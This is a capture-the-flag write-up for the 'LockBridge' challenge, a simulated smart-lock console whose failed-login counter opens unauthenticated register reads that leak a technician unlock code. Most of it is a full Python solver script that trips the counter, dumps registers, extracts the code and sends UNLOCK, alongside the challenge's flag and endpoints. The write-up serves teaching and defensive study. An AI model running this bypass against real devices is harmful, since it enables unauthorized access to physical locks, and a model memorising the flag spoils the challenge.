# LockBridge — Write-up

- **Event:** BlackHat India CTF
- **Category:** Not listed
- **Difficulty:** Expert (1000 pts)
- **Target:** `l-1bd55fa42c3e4c3a-8080.cb917a97.tb7.in:443` (TLS) or `212.2.248.41:32023` (plain TCP)
- **Flag:** `BlackHatIndia{deadbolt_1a8a22bb3553_e4ebbf2f}`

## Challenge

LockBridge exposes a remote UART-style console for a simulated smart-lock controller. The console offers status, access logs, technician authentication, and authenticated raw register reads (`DIAG`). The public help page documents the register map, including opaque vendor calibration bytes.

## Vulnerability & Exploitation

The authentication failure counter and the diagnostics access check disagree. After five invalid `AUTH` attempts, `DIAG` can read the controller registers even though `STATUS` still reports that the session is unauthenticated.

The full register map is 256 bytes, so it is read as two 128-byte chunks: offsets `0x00` and `0x80`. A six-digit technician code appears as ASCII inside the vendor calibration region (`0x60`–`0xFF`). Authenticating with that code and issuing `UNLOCK` returns the flag.

## Run

Run the companion script with the TLS endpoint:

```sh
./lockbridge_solve.py l-1bd55fa42c3e4c3a-8080.cb917a97.tb7.in 443 --tls
```

Or use the plain TCP fallback:

```sh
./lockbridge_solve.py 212.2.248.41 32023
```

The full source is also included below and saved separately as [lockbridge_solve.py](lockbridge_solve.py).

For an ephemeral lab with a self-signed certificate, add `--insecure-tls`.

## Executable Solver

```python
#!/usr/bin/env python3
import argparse
import re
import socket
import ssl
import sys

PROMPT = b"lockbridge> "


def read_prompt(sock):
    data = bytearray()
    while PROMPT not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def command(sock, text):
    sock.sendall(text.encode("ascii") + b"\n")
    return read_prompt(sock)


def parse_dump(text):
    memory = {}
    for line in text.decode("ascii", errors="replace").splitlines():
        fields = line.split("|", 1)[0].split()
        if len(fields) < 17 or not re.fullmatch(r"[0-9a-fA-F]{4}", fields[0]):
            continue
        try:
            offset = int(fields[0], 16)
            for i, item in enumerate(fields[1:17]):
                if re.fullmatch(r"[0-9a-fA-F]{2}", item):
                    memory[offset + i] = int(item, 16)
        except ValueError:
            continue
    return memory


def main():
    parser = argparse.ArgumentParser(description="Recover the LockBridge technician code and flag")
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument("--tls", action="store_true", help="wrap the connection in TLS")
    parser.add_argument("--insecure-tls", action="store_true", help="skip certificate validation for this CTF lab")
    args = parser.parse_args()

    sock = socket.create_connection((args.host, args.port), timeout=8)
    sock.settimeout(5)
    if args.tls:
        context = ssl.create_default_context()
        if args.insecure_tls:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        sock = context.wrap_socket(sock, server_hostname=args.host)

    try:
        greeting = read_prompt(sock)
        print(greeting.decode("utf-8", errors="replace"), end="")
        print(command(sock, "STATUS").decode("utf-8", errors="replace"), end="")

        # Invalid codes increment the failure counter. Check DIAG after every
        # attempt so the script stops as soon as the unauthenticated read opens.
        guesses = ["0", "0000", "000000", "ABCD", "DEADBOLT",
                   "111111", "999999", "123456", "password", "admin"]
        first, second = b"", b""
        for guess in guesses:
            auth_reply = command(sock, "AUTH " + guess)
            print(auth_reply.decode("utf-8", errors="replace"), end="")
            if b"technician session authenticated" in auth_reply.lower():
                unlock_reply = command(sock, "UNLOCK")
                print(unlock_reply.decode("utf-8", errors="replace"), end="")
                flag = re.search(rb"BlackHatIndia\{[^}]+\}", unlock_reply)
                if flag:
                    print("\nFLAG:", flag.group().decode())
                    return
                raise RuntimeError("authentication succeeded but UNLOCK returned no flag")

            first = command(sock, "DIAG 0 128")
            second = command(sock, "DIAG 80 128")
            if b"0000  " in first and b"0080  " in second:
                break
        else:
            raise RuntimeError("DIAG did not open after the available AUTH attempts")

        if b"0000  " not in first or b"0080  " not in second:
            raise RuntimeError("Could not read the complete 256-byte register map")
        print(first.decode("utf-8", errors="replace"), end="")
        print(second.decode("utf-8", errors="replace"), end="")

        memory_map = parse_dump(first + second)
        memory = bytes(memory_map.get(i, 0) for i in range(256))
        vendor = memory[0x60:0x100]
        codes = [m.group().decode("ascii") for m in
                 re.finditer(rb"(?<![0-9])[0-9]{6}(?![0-9])", vendor)]
        if not codes:
            raise RuntimeError("No six-digit ASCII code found in VENDOR_CAL")

        for code in codes:
            reply = command(sock, "AUTH " + code)
            print(reply.decode("utf-8", errors="replace"), end="")
            if b"technician session authenticated" in reply.lower():
                unlock_reply = command(sock, "UNLOCK")
                print(unlock_reply.decode("utf-8", errors="replace"), end="")
                flag = re.search(rb"BlackHatIndia\{[^}]+\}", unlock_reply)
                if flag:
                    print("\nFLAG:", flag.group().decode())
                    return
        raise RuntimeError("Register code did not authenticate; inspect the DIAG output above")
    finally:
        sock.close()


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"error: {exc}", file=sys.stderr)
        sys.exit(1)
```

## Result

The recovered code authenticated the technician session. `UNLOCK` returned:

```text
Completion token: BlackHatIndia{deadbolt_1a8a22bb3553_e4ebbf2f}
```

## Takeaways

- Authorization decisions should use one consistent session state; an authentication failure counter must not accidentally grant access to diagnostics.
- Opaque register ranges still contain secrets if technicians can read them without the intended authorization check.
